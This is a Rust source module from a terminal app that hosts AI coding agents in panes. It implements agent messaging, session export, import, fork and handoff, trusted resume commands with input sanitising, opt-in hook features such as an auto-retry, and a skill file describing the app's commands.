// 35. Agent commands
//
// What cmux does around its agents, beyond hooks (those are in agents.rs and agentkit.rs):
//
//   agent message / agent inbox   one pane's agent leaves a message for another's
//   sessions                      every agent session the app knows, by pane
//   session export / import       the open workspaces as a file, and back
//   session move                  continue one pane's agent session in another pane
//   fork                          a copy of a session in a new split
//   handoff                       start another agent on the work of a pane's agent
//   surface resume set|show|...   what a pane starts again with after a restart
//   skills install                teach Claude and Codex the aiconsole commands
//
// And three things the hook news switches on in aiconsole.json:
//   automation.agentAutoResume     send `continue` after a retryable error (off)
//   automation.workspaceAutoNaming name a workspace and its tab from the first prompt (off)
//   sidebar.showAgentUsage         a pill with the model and the tokens used (off)
// Each is off unless asked for: they act on an agent by themselves, or read its files.
//
// The turn rail: each prompt sent to an agent leaves a tick on its scrollbar.
//
// Contents:
//   35.1 What a pane remembers
//   35.2 Helpers for the hook news
//   35.3 The command line
//   35.4 The commands in the app
//   35.5 Hook news in the app
//   35.6 Skills
//   35.7 Tests

use std::io::Write;
use std::path::{Path, PathBuf};
use std::time::Duration;

use gpui::{Context, SharedString};
use serde_json::{Map, Value, json};

use crate::cli::{Pill, number_param, text_param};
use crate::session::{Session, valid_id};
use crate::{AiConsole, LiveChat, Status, home_folder, settings_file, settings_folder, short};

// 35.1 What a pane remembers

/// What each pane keeps for these features. It is not saved, except the bindings.
#[derive(Default, Clone, Debug, PartialEq)]
pub struct AgentState {
    /// Messages other panes' agents left, oldest first.
    pub inbox: Vec<Message>,
    /// What this pane starts again with after a restart.
    pub bindings: Vec<Binding>,
    /// The scrollbar rows where a prompt was sent (the turn rail).
    pub marks: Vec<u64>,
    /// How many times `continue` was sent since the agent last finished a turn, and which
    /// scheduled one is the live one.
    pub retries: u32,
    pub retry_token: u32,
}

#[derive(Clone, Debug, PartialEq)]
pub struct Message {
    pub from: u64,
    pub name: String,
    pub text: String,
}

/// A command to type into a pane after a restart.
#[derive(Clone, Debug, PartialEq)]
pub struct Binding {
    pub kind: String,
    pub checkpoint: String,
    pub shell: String,
    /// The folder it belongs to: it is trusted only in a pane that is there.
    pub cwd: String,
    /// Environment values for the command, with token-like names already dropped.
    pub env: Vec<(String, String)>,
}

/// The most messages one pane keeps, and the most characters of one.
const INBOX_KEPT: usize = 50;
const MESSAGE_CHARS: usize = 4000;
/// Prompts marked on one pane's scrollbar.
const MARKS_KEPT: usize = 200;

impl Binding {
    pub fn to_json(&self) -> Value {
        let env: Map<String, Value> = (self.env.iter())
            .map(|(key, value)| (key.clone(), json!(value)))
            .collect();
        json!({
            "kind": self.kind, "checkpoint": self.checkpoint, "shell": self.shell,
            "cwd": self.cwd, "env": env,
        })
    }

    pub fn from_json(json: &Value) -> Option<Binding> {
        let text = |name: &str| json.get(name).and_then(Value::as_str).map(String::from);
        let env = json.get("env").and_then(Value::as_object).map(|env| {
            let pairs = env
                .iter()
                .filter_map(|(key, value)| Some((key.clone(), value.as_str()?.to_string())));
            pairs
                .filter(|(key, value)| clean_env(key, value))
                .collect::<Vec<_>>()
        });
        Some(Binding {
            kind: text("kind").unwrap_or_default(),
            checkpoint: text("checkpoint").unwrap_or_default(),
            shell: text("shell").filter(|shell| plain_line(shell))?,
            cwd: text("cwd").unwrap_or_default(),
            env: env.unwrap_or_default(),
        })
    }

    /// Whether it may start by itself: its command starts with a prefix he approved in
    /// aiconsole.json (terminal.trustedResumeCommands), and the pane is in its folder.
    pub fn trusted(&self, config: &str, folder: &Path) -> bool {
        let all = crate::config::read_json(config).unwrap_or_default();
        let approved = all["terminal"]["trustedResumeCommands"].as_array();
        let approved = approved.is_some_and(|list| {
            let prefixes = list.iter().filter_map(Value::as_str);
            prefixes
                .filter(|prefix| !prefix.trim().is_empty())
                .filter_map(|prefix| self.shell.strip_prefix(prefix))
                .any(|rest| !chains_commands(rest))
        });
        let here = Path::new(&self.cwd)
            .as_os_str()
            .eq_ignore_ascii_case(folder.as_os_str());
        approved && here
    }

    /// The line typed into the pane: the environment first, in the pane's shell's way.
    pub fn line(&self, powershell: bool) -> String {
        let set: String = self
            .env
            .iter()
            .map(|(key, value)| match powershell {
                true => format!("$env:{key}='{value}'; "),
                false => format!("set \"{key}={value}\"&& "),
            })
            .collect();
        format!("{set}{}\r", self.shell)
    }
}

/// A single line of plain text that is safe to type: no control characters.
fn plain_line(text: &str) -> bool {
    !text.trim().is_empty() && text.len() <= 1000 && !text.chars().any(char::is_control)
}

/// Names that hold secrets: a resume binding never stores them.
pub fn sensitive(key: &str) -> bool {
    let key = key.to_ascii_uppercase();
    [
        "TOKEN",
        "SECRET",
        "PASSWORD",
        "PASSWD",
        "KEY",
        "CREDENTIAL",
        "AUTH",
        "COOKIE",
    ]
    .iter()
    .any(|word| key.contains(word))
}

/// An environment pair that may be stored and typed: a plain name, and a value that can't
/// end its quote or the line.
fn clean_env(key: &str, value: &str) -> bool {
    let name = !key.is_empty() && key.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
    let quiet = !value
        .chars()
        .any(|c| c.is_control() || matches!(c, '\'' | '"' | '&' | '|' | '^'));
    name && quiet && !sensitive(key)
}

/// `A=1,B=2` as pairs, without the ones `clean_env` refuses.
pub fn parse_env(text: &str) -> Vec<(String, String)> {
    let pairs = text.split(',').filter_map(|pair| pair.split_once('='));
    let pairs = pairs.map(|(key, value)| (key.trim().to_string(), value.trim().to_string()));
    pairs.filter(|(key, value)| clean_env(key, value)).collect()
}

// 35.2 Helpers for the hook news

/// Whether an error text is one a new try can cure: the service is busy or the connection
/// dropped. A refusal, a missing sign-in or a spent quota is not.
pub fn retryable(error: &str) -> bool {
    let error = error.to_lowercase();
    let no = [
        "unauthorized",
        "invalid api key",
        "credit",
        "quota",
        "billing",
        "not logged in",
    ];
    let yes = [
        "overloaded",
        "capacity",
        "connection",
        "timed out",
        "timeout",
        "temporarily unavailable",
        "econnreset",
        "529",
        "503",
        "502",
        "504",
        "try again",
    ];
    !no.iter().any(|word| error.contains(word)) && yes.iter().any(|word| error.contains(word))
}

/// How long to wait before the nth `continue` (counting from 0), and how many are sent.
pub const RETRIES: u32 = 3;

pub fn retry_delay(attempt: u32) -> Duration {
    Duration::from_secs([30, 120, 300][attempt.min(RETRIES - 1) as usize])
}

/// A workspace's name from the first prompt: its first line, cut short. None for a slash
/// command or a few letters.
pub fn prompt_name(prompt: &str) -> Option<String> {
    let line = prompt
        .lines()
        .map(str::trim)
        .find(|line| !line.is_empty())?;
    if line.starts_with('/') {
        return None;
    }
    let flat = line.split_whitespace().collect::<Vec<_>>().join(" ");
    let flat: String = flat.chars().filter(|c| !c.is_control()).collect();
    if flat.chars().count() < 3 {
        return None;
    }
    Some(match flat.chars().count() > 40 {
        true => flat.chars().take(39).collect::<String>() + "…",
        false => flat,
    })
}

/// The model and the context an agent's transcript says it used, as one line: the last
/// assistant message that has usage. Claude Code's transcript is JSON lines with
/// message.model and message.usage.
pub fn transcript_usage(text: &str) -> Option<String> {
    for line in text.lines().rev() {
        let Ok(entry) = serde_json::from_str::<Value>(line) else {
            continue;
        };
        let usage = &entry["message"]["usage"];
        let Some(model) = entry["message"]["model"].as_str() else {
            continue;
        };
        if !usage.is_object() {
            continue;
        }
        let count = |name: &str| usage[name].as_u64().unwrap_or(0);
        let used = count("input_tokens")
            + count("cache_read_input_tokens")
            + count("cache_creation_input_tokens");
        return Some(format!("{} · {} used", model_name(model), tokens(used)));
    }
    None
}

/// "claude-opus-4-5-20251101" as "opus-4-5".
fn model_name(model: &str) -> String {
    let name = model.strip_prefix("claude-").unwrap_or(model);
    let parts: Vec<&str> = name.split('-').collect();
    let keep = parts
        .iter()
        .take_while(|part| !(part.len() == 8 && part.chars().all(|c| c.is_ascii_digit())));
    keep.copied().collect::<Vec<_>>().join("-")
}

fn tokens(count: u64) -> String {
    match count {
        0..1000 => format!("{count} tokens"),
        _ => format!("{}k tokens", (count + 500) / 1000),
    }
}

/// The last part of a transcript file: it grows all session, and only its end matters.
fn read_tail(file: &Path) -> Option<String> {
    use std::io::{Read, Seek, SeekFrom};
    const TAIL: u64 = 256 * 1024;

    if file.extension().is_none_or(|ext| ext != "jsonl") {
        return None;
    }
    let mut open = std::fs::File::open(file).ok()?;
    let len = open.metadata().ok()?.len();
    open.seek(SeekFrom::Start(len.saturating_sub(TAIL))).ok()?;
    let mut bytes = Vec::new();
    open.take(TAIL).read_to_end(&mut bytes).ok()?;
    Some(String::from_utf8_lossy(&bytes).into_owned())
}

/// A setting from aiconsole.json: `section` and `name`, as a switch that is off unless set.
fn switched_on(section: &str, name: &str) -> bool {
    let text = std::fs::read_to_string(settings_file()).unwrap_or_default();
    let all = crate::config::read_json(&text).unwrap_or_default();
    all[section][name].as_bool().unwrap_or(false)
}

// 35.3 The command line

/// `agent`, `sessions`, `session`, `fork`, `handoff` and `surface resume` as a method and
/// its params. `own` is the pane the command runs in.
pub fn call_line(
    command: &str,
    words: &[&str],
    flags: &Map<String, Value>,
    own: Option<&str>,
    folder: &str,
    want_json: bool,
) -> Result<(&'static str, Value, bool), String> {
    let flag = |name: &str| flags.get(name).cloned();
    let chat = || {
        ["chat", "surface", "panel", "pane"]
            .iter()
            .find_map(|name| flag(name))
            .or_else(|| own.map(|own| json!(own)))
            .ok_or_else(|| "which pane? use --chat N".to_string())
    };
    let sub = words.first().copied().unwrap_or_default();
    let rest = &words[words.len().min(1)..];
    let file = |what: &str| -> Result<String, String> {
        let name = rest
            .first()
            .ok_or_else(|| format!("which file? give the path to {what}"))?;
        Ok(match Path::new(name).is_absolute() {
            true => (*name).to_string(),
            false => Path::new(folder).join(name).display().to_string(),
        })
    };

    let (method, params) = match (command, sub) {
        ("sessions", _) | ("agent", "sessions") => ("agent.sessions", json!({})),
        ("agent", "message") => {
            let to = flag("to").or_else(|| rest.first().map(|word| json!(word)));
            let skip = usize::from(flag("to").is_none());
            let text = rest
                .iter()
                .skip(skip)
                .copied()
                .collect::<Vec<_>>()
                .join(" ");
            let to = to.ok_or("to which pane? use --to N")?;
            if text.is_empty() {
                return Err("what should it say? give the message".into());
            }
            (
                "agent.message",
                json!({ "chat": chat()?, "to": to, "text": text }),
            )
        }
        ("agent", "inbox") => (
            "agent.inbox",
            json!({ "chat": chat()?, "peek": flag("peek") }),
        ),
        ("agent", _) => {
            return Err(
                "usage: aiconsole agent message --to N TEXT | inbox [--peek] | sessions | sleep | wake"
                    .into()
            );
        }
        ("session", "export") => (
            "session.export",
            json!({ "path": file("save the session to")? }),
        ),
        ("session", "import") => (
            "session.import",
            json!({ "path": file("read the session from")? }),
        ),
        ("session", "move") => {
            let to = flag("to").or_else(|| rest.first().map(|word| json!(word)));
            (
                "session.move",
                json!({ "chat": chat()?, "to": to.ok_or("to which pane? use --to N")? }),
            )
        }
        ("session", "fork") => return call_line("fork", rest, flags, own, folder, want_json),
        ("session", "handoff") => return call_line("handoff", rest, flags, own, folder, want_json),
        ("session", "list") => ("agent.sessions", json!({})),
        ("session", _) => {
            return Err(
                "usage: aiconsole session export FILE | import FILE | move --to N | list".into(),
            );
        }
        ("fork", _) => {
            let direction = flag("direction").or_else(|| words.first().map(|word| json!(word)));
            (
                "session.fork",
                json!({ "chat": chat()?, "direction": direction.unwrap_or(json!("right")) }),
            )
        }
        ("handoff", _) => {
            let to = flag("to").or_else(|| words.first().map(|word| json!(word)));
            ("session.handoff", json!({ "chat": chat()?, "to": to }))
        }
        ("surface", "resume") => {
            let action = rest.first().copied().unwrap_or("show");
            let params = json!({
                "chat": chat()?, "kind": flag("kind"), "checkpoint": flag("checkpoint"),
                "shell": flag("shell"), "cwd": flag("cwd"), "env": flag("env"),
                "agent": flag("agent"), "session": flag("session"),
            });
            match action {
                "set" => ("surface.resume.set", params),
                "show" => ("surface.resume.show", params),
                "clear" => ("surface.resume.clear", params),
                "run" => ("surface.resume.run", params),
                _ => {
                    return Err(
                        "usage: aiconsole surface resume set|show|clear|run [options]".into(),
                    );
                }
            }
        }
        ("surface", _) => {
            return Err("usage: aiconsole surface resume set|show|clear|run [options]".into());
        }
        _ => return Err(format!("unknown command: {command}")),
    };
    Ok((method, params, want_json))
}

/// The methods the app answers here, for `capabilities`.
pub const METHODS: &[&str] = &[
    "agent.message",
    "agent.inbox",
    "agent.sessions",
    "session.export",
    "session.import",
    "session.move",
    "session.fork",
    "session.handoff",
    "surface.resume.set",
    "surface.resume.show",
    "surface.resume.clear",
    "surface.resume.run",
];

/// A result as text for the person at the console. None for a method that isn't ours.
pub fn render(method: &str, result: &Value) -> Option<String> {
    let rows = result.as_array().map(Vec::as_slice).unwrap_or_default();
    Some(match method {
        "agent.sessions" => {
            if rows.is_empty() {
                return Some("no agent sessions".into());
            }
            let lines: Vec<String> = (rows.iter())
                .map(|row| {
                    let text = |name: &str| row[name].as_str().unwrap_or_default().to_string();
                    let (agent, session, name) = (text("agent"), text("session"), text("name"));
                    format!(
                        "{}  {name}  {agent}  {session}  {}",
                        row["chat"],
                        text("status")
                    )
                })
                .collect();
            lines.join("\n")
        }
        "agent.inbox" => {
            let messages = result["messages"]
                .as_array()
                .map(Vec::as_slice)
                .unwrap_or_default();
            if messages.is_empty() {
                return Some("no messages".into());
            }
            let lines: Vec<String> = (messages.iter())
                .map(|one| {
                    let (name, text) = (one["name"].as_str(), one["text"].as_str());
                    format!(
                        "from {} ({}): {}",
                        name.unwrap_or("?"),
                        one["from"],
                        text.unwrap_or_default()
                    )
                })
                .collect();
            lines.join("\n")
        }
        "agent.message" => "sent".into(),
        "session.export" => format!("saved to {}", result["path"].as_str().unwrap_or_default()),
        "session.import" => format!("opened {} workspaces", result["workspaces"]),
        "session.move" => format!("moved to pane {}", result["chat"]),
        "session.fork" | "session.handoff" => format!("chat {}", result["chat"]),
        "surface.resume.show" => {
            let mut lines = Vec::new();
            if let Some(agent) = result["agent"].as_object() {
                lines.push(format!(
                    "agent {} session {}",
                    agent["agent"], agent["session"]
                ));
            }
            for one in result["bindings"]
                .as_array()
                .map(Vec::as_slice)
                .unwrap_or_default()
            {
                let trust = if one["trusted"] == true {
                    "trusted"
                } else {
                    "not trusted"
                };
                let (kind, checkpoint) = (one["kind"].as_str(), one["checkpoint"].as_str());
                let shell = one["shell"].as_str().unwrap_or_default();
                lines.push(format!(
                    "{} {}  {shell}  ({trust})",
                    kind.unwrap_or("?"),
                    checkpoint.unwrap_or("")
                ));
            }
            if lines.is_empty() {
                "nothing to resume".into()
            } else {
                lines.join("\n")
            }
        }
        "surface.resume.set" | "surface.resume.clear" | "surface.resume.run" => "ok".into(),
        _ => return None,
    })
}

// 35.4 The commands in the app

impl AiConsole {
    pub fn agent_method(
        &mut self,
        method: &str,
        params: &Value,
        cx: &mut Context<Self>,
    ) -> Result<Value, String> {
        match method {
            "agent.message" => self.agent_message(params),
            "agent.inbox" => {
                let peek = params["peek"].as_bool().unwrap_or(false) || params["peek"] == "true";
                let chat = self.terminal_mut(params, "chat")?;
                let messages: Vec<Value> = chat
                    .agent_state
                    .inbox
                    .iter()
                    .map(|one| json!({ "from": one.from, "name": one.name, "text": one.text }))
                    .collect();
                if !peek {
                    chat.agent_state.inbox.clear();
                }
                Ok(json!({ "messages": messages }))
            }
            "agent.sessions" => Ok(self.agent_sessions()),
            "session.export" => {
                let path = text_param(params, "path")?;
                if self.saved.is_empty() {
                    return Err("nothing saved yet; try again in a few seconds".into());
                }
                std::fs::write(path, &self.saved)
                    .map_err(|err| format!("could not write {path}: {err}"))?;
                Ok(json!({ "path": path }))
            }
            "session.import" => {
                let path = text_param(params, "path")?;
                let text = std::fs::read_to_string(path)
                    .map_err(|err| format!("could not read {path}: {err}"))?;
                let session = Session::from_json(&text).map_err(|err| format!("{path}: {err}"))?;
                let config = std::fs::read_to_string(settings_file()).unwrap_or_default();
                let resume = crate::session::auto_resume(&config);
                self.restore_workspaces(&session.workspaces, resume, cx);
                Ok(json!({ "workspaces": session.workspaces.len() }))
            }
            "session.move" => self.session_move(params),
            "session.fork" => self.session_fork(params, cx),
            "session.handoff" => self.session_handoff(params, cx),
            "surface.resume.set" => self.resume_set(params),
            "surface.resume.show" => self.resume_show(params),
            "surface.resume.clear" => self.resume_clear(params),
            "surface.resume.run" => self.resume_run(params),
            _ => Err(format!("unknown method: {method}")),
        }
    }

    /// A pane that is a terminal (a shell or a chat), by the number in `name`.
    fn terminal_mut(&mut self, params: &Value, name: &str) -> Result<&mut LiveChat, String> {
        let id = number_param(params, name)?;
        self.chats
            .iter_mut()
            .find(|chat| chat.id == id)
            .ok_or_else(|| format!("no terminal {id}"))
    }

    fn agent_message(&mut self, params: &Value) -> Result<Value, String> {
        let from = number_param(params, "chat")?;
        let to = number_param(params, "to")?;
        let text: String = text_param(params, "text")?
            .chars()
            .take(MESSAGE_CHARS)
            .collect();
        let name = self
            .chats
            .iter()
            .find(|chat| chat.id == from)
            .map(|chat| chat.label().to_string());

        let target = self.terminal_mut(params, "to")?;
        let name = name.unwrap_or_else(|| format!("pane {from}"));
        target.agent_state.inbox.push(Message {
            from,
            name: name.clone(),
            text: text.clone(),
        });
        let extra = target.agent_state.inbox.len().saturating_sub(INBOX_KEPT);
        target.agent_state.inbox.drain(..extra);

        self.notify_chat(to, format!("Message from {name}"), short(&text));
        Ok(json!({}))
    }

    fn agent_sessions(&self) -> Value {
        let rows = self.chats.iter().filter_map(|chat| {
            let (tool, id) = chat.agent.as_ref()?;
            let workspace = self
                .workspaces
                .iter()
                .find(|w| w.chats().contains(&chat.id));
            Some(json!({
                "chat": chat.id, "name": chat.name.to_string(), "agent": tool.program,
                "session": id, "folder": chat.info.folder.display().to_string(),
                "workspace": workspace.map(|w| w.id), "status": chat.status.label(),
            }))
        });
        Value::Array(rows.collect())
    }

    /// Continue one pane's agent session in another pane (a shell), and forget it in the
    /// first so a restart doesn't start it twice. The first pane's program is left running.
    fn session_move(&mut self, params: &Value) -> Result<Value, String> {
        let (from, to) = (number_param(params, "chat")?, number_param(params, "to")?);
        if from == to {
            return Err("that is the same pane".into());
        }
        let target = self
            .chats
            .iter()
            .find(|chat| chat.id == to)
            .ok_or_else(|| format!("no terminal {to}"))?;
        if target.tool.is_some() {
            return Err("the target must be a terminal, not an agent's own pane".into());
        }
        let (tool, id) = self
            .terminal_mut(params, "chat")?
            .agent
            .clone()
            .ok_or("that pane has no agent session")?;
        let line =
            crate::session::resume_line(tool, &id).ok_or("that session can't be continued")?;

        let target = self.terminal_mut(params, "to")?;
        target.agent = Some((tool, id));
        target.paste_line(&line);
        self.terminal_mut(params, "chat")?.agent = None;
        Ok(json!({ "chat": to }))
    }

    /// A copy of a session, in a new split beside the pane.
    fn session_fork(&mut self, params: &Value, cx: &mut Context<Self>) -> Result<Value, String> {
        let from = number_param(params, "chat")?;
        let chat = self.terminal_mut(params, "chat")?;
        let (tool, id) = chat.agent.clone().ok_or("that pane has no agent session")?;
        let folder = chat.info.folder.display().to_string();
        let line = crate::agentkit::fork_line(tool, &id)
            .ok_or_else(|| format!("{} can't fork a session", tool.name))?;

        let direction = params["direction"].as_str().unwrap_or("right");
        let split = json!({
            "direction": direction, "chat": from, "folder": folder, "command": line.trim_end(),
        });
        let made = self.pane_split(&split, cx)?;
        Ok(json!({ "chat": made["chat"] }))
    }

    /// Start another agent on a pane's work, with a file of what is known: where it is, what
    /// the agent last said and what is on its screen.
    fn session_handoff(&mut self, params: &Value, cx: &mut Context<Self>) -> Result<Value, String> {
        let from = number_param(params, "chat")?;
        let chat = self.terminal_mut(params, "chat")?;
        let from_agent = chat
            .agent
            .as_ref()
            .map(|(tool, id)| (tool.name, id.clone()));
        let rows = chat.screen.iter().rev().map(|row| row.text.trim_end());
        let mut screen: Vec<&str> = rows.skip_while(|row| row.is_empty()).take(60).collect();
        screen.reverse();
        let screen = screen.join("\n");
        let (folder, last) = (
            chat.info.folder.display().to_string(),
            chat.last.to_string(),
        );

        let wanted = params["to"].as_str().map(str::to_lowercase);
        let to = wanted.unwrap_or_else(|| match from_agent.as_ref().map(|(name, _)| *name) {
            Some("Claude") => "codex".into(),
            _ => "claude".into(),
        });
        let tool = crate::agentkit::tool_of(&to).ok_or_else(|| format!("unknown agent: {to}"))?;

        let text = handoff_text(from_agent.as_ref(), &folder, &last, &screen);
        let folder_for_files = settings_folder().join("handoffs");
        std::fs::create_dir_all(&folder_for_files).map_err(|err| err.to_string())?;
        let file = handoff_file(&folder_for_files, self.number, from);
        std::fs::write(&file, text).map_err(|err| err.to_string())?;

        let command = handoff_command(tool.program, &file);
        let split =
            json!({ "direction": "right", "chat": from, "folder": folder, "command": command });
        let made = self.pane_split(&split, cx)?;
        Ok(json!({ "chat": made["chat"], "file": file.display().to_string() }))
    }

    fn resume_set(&mut self, params: &Value) -> Result<Value, String> {
        // An agent and its session id, for one whose hooks aren't known here.
        if let (Some(agent), Some(session)) = (params["agent"].as_str(), params["session"].as_str())
        {
            let tool =
                crate::agentkit::tool_of(agent).ok_or_else(|| format!("unknown agent: {agent}"))?;
            if !valid_id(session) {
                return Err("a session id is letters, digits, - and _".into());
            }
            self.terminal_mut(params, "chat")?.agent = Some((tool, session.to_string()));
            return Ok(json!({}));
        }

        let shell = text_param(params, "shell")
            .map_err(|_| "give --shell COMMAND, or --agent A --session ID")?;
        if !plain_line(shell) {
            return Err("the command must be one line of plain text".into());
        }
        let chat = self.terminal_mut(params, "chat")?;
        let text = |name: &str| params[name].as_str().map(String::from);
        let binding = Binding {
            kind: text("kind").unwrap_or_else(|| "shell".into()),
            checkpoint: text("checkpoint").unwrap_or_default(),
            shell: shell.to_string(),
            cwd: text("cwd").unwrap_or_else(|| chat.info.folder.display().to_string()),
            env: text("env").map(|env| parse_env(&env)).unwrap_or_default(),
        };

        let same = |old: &Binding| old.kind == binding.kind && old.checkpoint == binding.checkpoint;
        chat.agent_state.bindings.retain(|old| !same(old));
        chat.agent_state.bindings.push(binding);
        Ok(json!({}))
    }

    fn resume_show(&mut self, params: &Value) -> Result<Value, String> {
        let config = std::fs::read_to_string(settings_file()).unwrap_or_default();
        let chat = self.terminal_mut(params, "chat")?;
        let folder = chat.info.folder.clone();

        let bindings: Vec<Value> = (chat.agent_state.bindings.iter())
            .map(|one| {
                let mut json = one.to_json();
                json["trusted"] = json!(one.trusted(&config, &folder));
                json
            })
            .collect();
        let agent = chat
            .agent
            .as_ref()
            .map(|(tool, id)| json!({ "agent": tool.program, "session": id }));
        Ok(json!({ "agent": agent, "bindings": bindings }))
    }

    fn resume_clear(&mut self, params: &Value) -> Result<Value, String> {
        let checkpoint = params["checkpoint"].as_str().map(String::from);
        let chat = self.terminal_mut(params, "chat")?;
        match checkpoint {
            Some(name) => chat
                .agent_state
                .bindings
                .retain(|one| one.checkpoint != name),
            None => {
                chat.agent_state.bindings.clear();
                chat.agent = None;
            }
        }
        Ok(json!({}))
    }

    /// Type a binding into the pane by hand, trusted or not: that is the manual restore.
    fn resume_run(&mut self, params: &Value) -> Result<Value, String> {
        let checkpoint = params["checkpoint"].as_str().map(String::from);
        let chat = self.terminal_mut(params, "chat")?;
        let powershell = chat.model.contains("pwsh");
        let lines: Vec<String> = (chat.agent_state.bindings.iter())
            .filter(|one| {
                checkpoint
                    .as_ref()
                    .is_none_or(|name| &one.checkpoint == name)
            })
            .map(|one| one.line(powershell))
            .collect();
        if lines.is_empty() {
            return Err("no such binding".into());
        }
        lines.iter().for_each(|line| chat.paste_line(line));
        Ok(json!({}))
    }
}

impl LiveChat {
    /// Type a line (ending in \r) into the program, as if typed by hand.
    pub fn paste_line(&mut self, line: &str) {
        let _ = self.hidden.writer.write_all(line.as_bytes());
        self.shown = true;
    }
}

/// What the file a handoff leaves holds.
fn handoff_text(
    from: Option<&(&'static str, String)>,
    folder: &str,
    last: &str,
    screen: &str,
) -> String {
    let who = match from {
        Some((name, id)) => format!("{name} (session {id})"),
        None => "another agent".to_string(),
    };
    let mut text = format!("# Handoff\n\n{who} was working in `{folder}`.\n\n");
    if !last.is_empty() {
        text += &format!("Its last message:\n\n{last}\n\n");
    }
    text += &format!("What was on its screen:\n\n```\n{screen}\n```\n");
    text
}

/// Whether the rest of a line after an approved prefix could start another command, which
/// the approval never covered.
fn chains_commands(rest: &str) -> bool {
    rest.contains(['&', '|', ';', '<', '>', '`', '\n', '\r']) || rest.contains("$(")
}

/// Where a pane's handoff notes go. The window's number is in the name because pane numbers
/// repeat from window to window.
fn handoff_file(folder: &Path, window: u32, from: u64) -> PathBuf {
    folder.join(format!("w{window}-{from}.md"))
}

/// The command that starts an agent with its first message. Claude, Codex and Gemini take
/// the message on the command line; the rest start empty and the file is named in the pane.
fn handoff_command(program: &str, file: &Path) -> String {
    let path = file.display().to_string().replace('\\', "/");
    let ask = format!("Read {path} and continue the work it describes.");
    match program {
        "claude" | "codex" => format!("{program} \"{ask}\""),
        "gemini" => format!("gemini -i \"{ask}\""),
        _ => format!("{program}  # handoff notes: {path}"),
    }
}

// 35.5 Hook news in the app

impl AiConsole {
    /// What the hook news does beyond the row's status (see hook_news in 10): the turn rail,
    /// naming, usage, and the retry after a retryable error. `json` is the news as sent.
    pub fn agent_news(&mut self, chat: u64, json: &str, cx: &mut Context<Self>) {
        let Ok(news) = serde_json::from_str::<Value>(json) else {
            return;
        };
        let event = news["hook_event_name"]
            .as_str()
            .or_else(|| news["type"].as_str());

        match event {
            Some("UserPromptSubmit") => {
                self.mark_prompt(chat);
                if let Some(name) = news["prompt"].as_str().and_then(prompt_name) {
                    self.name_from_prompt(chat, &name);
                }
            }
            Some("Stop" | "agent-turn-complete") => {
                if let Some(live) = self.chats.iter_mut().find(|live| live.id == chat) {
                    live.agent_state.retries = 0;
                    live.agent_state.retry_token += 1;
                }
                if let Some(file) = news["transcript_path"].as_str() {
                    self.show_usage(chat, Path::new(file));
                }
            }
            Some("StopFailure") => {
                let text = news["error"]
                    .as_str()
                    .or_else(|| news["last_assistant_message"].as_str());
                self.retry_later(chat, text.unwrap_or_default(), cx);
            }
            _ => {}
        }
    }

    /// A tick on the scrollbar at the row the prompt went in.
    fn mark_prompt(&mut self, chat: u64) {
        let Some(live) = self.chats.iter_mut().find(|live| live.id == chat) else {
            return;
        };
        let Ok(bar) = live.terminal.scrollbar() else {
            return;
        };
        let at = live.terminal.cursor_y().map_or(0, u64::from);
        let row = bar.total.saturating_sub(bar.len) + at;

        let marks = &mut live.agent_state.marks;
        if marks.last() != Some(&row) {
            marks.push(row);
        }
        let extra = marks.len().saturating_sub(MARKS_KEPT);
        marks.drain(..extra);
    }

    /// The workspace and the tab take the first prompt's start for a name, once, when
    /// nobody named them.
    fn name_from_prompt(&mut self, chat: u64, name: &str) {
        if !switched_on("automation", "workspaceAutoNaming") {
            return;
        }
        let shared = SharedString::from(name.to_string());
        if let Some(live) = self.chats.iter_mut().find(|live| live.id == chat)
            && live.renamed.is_none()
        {
            live.renamed = Some(shared.clone());
        }
        if let Some(workspace) = self
            .workspaces
            .iter_mut()
            .find(|w| w.chats().contains(&chat))
            && workspace.name.is_none()
        {
            workspace.name = Some(shared);
        }
    }

    /// A pill with the model and the tokens used, from the agent's transcript.
    fn show_usage(&mut self, chat: u64, file: &Path) {
        if !switched_on("sidebar", "showAgentUsage") {
            return;
        }
        let Some(line) = read_tail(file).and_then(|text| transcript_usage(&text)) else {
            return;
        };
        if let Some(live) = self.chats.iter_mut().find(|live| live.id == chat) {
            let pill = Pill::new("usage", &line);
            live.side.set_status(pill);
        }
    }

    /// After a retryable error, send `continue` once the wait is over, up to RETRIES times.
    /// Only while the pane still shows the error, and never for a question to him.
    fn retry_later(&mut self, chat: u64, error: &str, cx: &mut Context<Self>) {
        if !switched_on("automation", "agentAutoResume") || !retryable(error) {
            return;
        }
        let Some(live) = self.chats.iter_mut().find(|live| live.id == chat) else {
            return;
        };
        if (live.agent.is_none() && live.tool.is_none()) || live.agent_state.retries >= RETRIES {
            return;
        }
        live.agent_state.retry_token += 1;
        let (token, wait) = (
            live.agent_state.retry_token,
            retry_delay(live.agent_state.retries),
        );

        cx.spawn(async move |this, cx| {
            cx.background_executor().timer(wait).await;
            let _ = this.update(cx, |console, cx| {
                console.send_continue(chat, token);
                cx.notify();
            });
        })
        .detach();
    }

    /// The wait is over: if nothing happened in the pane since, type `continue`.
    fn send_continue(&mut self, chat: u64, token: u32) {
        let Some(live) = self.chats.iter_mut().find(|live| live.id == chat) else {
            return;
        };
        if live.status != Status::Error || live.asleep || live.agent_state.retry_token != token {
            return;
        }
        live.agent_state.retries += 1;
        live.paste_line("continue\r");
    }
}

// 35.6 Skills

/// The skill text: what the commands are, from the same list `--help` prints.
pub fn skill_text() -> String {
    let help = crate::cli::help_text();
    [
        "---",
        "name: aiconsole",
        "description: Drive the AIConsole terminal app from inside one of its panes: list panes, split, send text, read a screen, set a status, notify, leave a message for another agent. Use when the task is about AIConsole or its panes.",
        "---",
        "",
        "# AIConsole",
        "",
        "You are running in a pane of AIConsole when the AICONSOLE_CHAT environment variable is",
        "set. The `aiconsole` command (also `cmux`) talks to the app. These are its commands:",
        "",
        "```",
        &help,
        "```",
        "",
        "Useful moves:",
        "",
        "- `aiconsole list` shows every pane; `aiconsole read-screen --chat N --lines 40`",
        "  reads one.",
        "- `aiconsole new-split right --command \"npm test\"` runs something beside you.",
        "- `aiconsole set-status build ok --color green` puts a pill on your sidebar row.",
        "- `aiconsole agent message --to N \"text\"` leaves a message; the other agent reads it with",
        "  `aiconsole agent inbox`.",
        "- `aiconsole notify --title \"Done\" --body \"tests pass\"` asks him to look.",
        "",
    ]
    .join("\n")
}

/// Where the skill goes, for Claude and for Codex, under `home`.
fn skill_files(home: &Path) -> [PathBuf; 2] {
    [".claude", ".codex"].map(|folder| {
        home.join(folder)
            .join("skills")
            .join("aiconsole")
            .join("SKILL.md")
    })
}

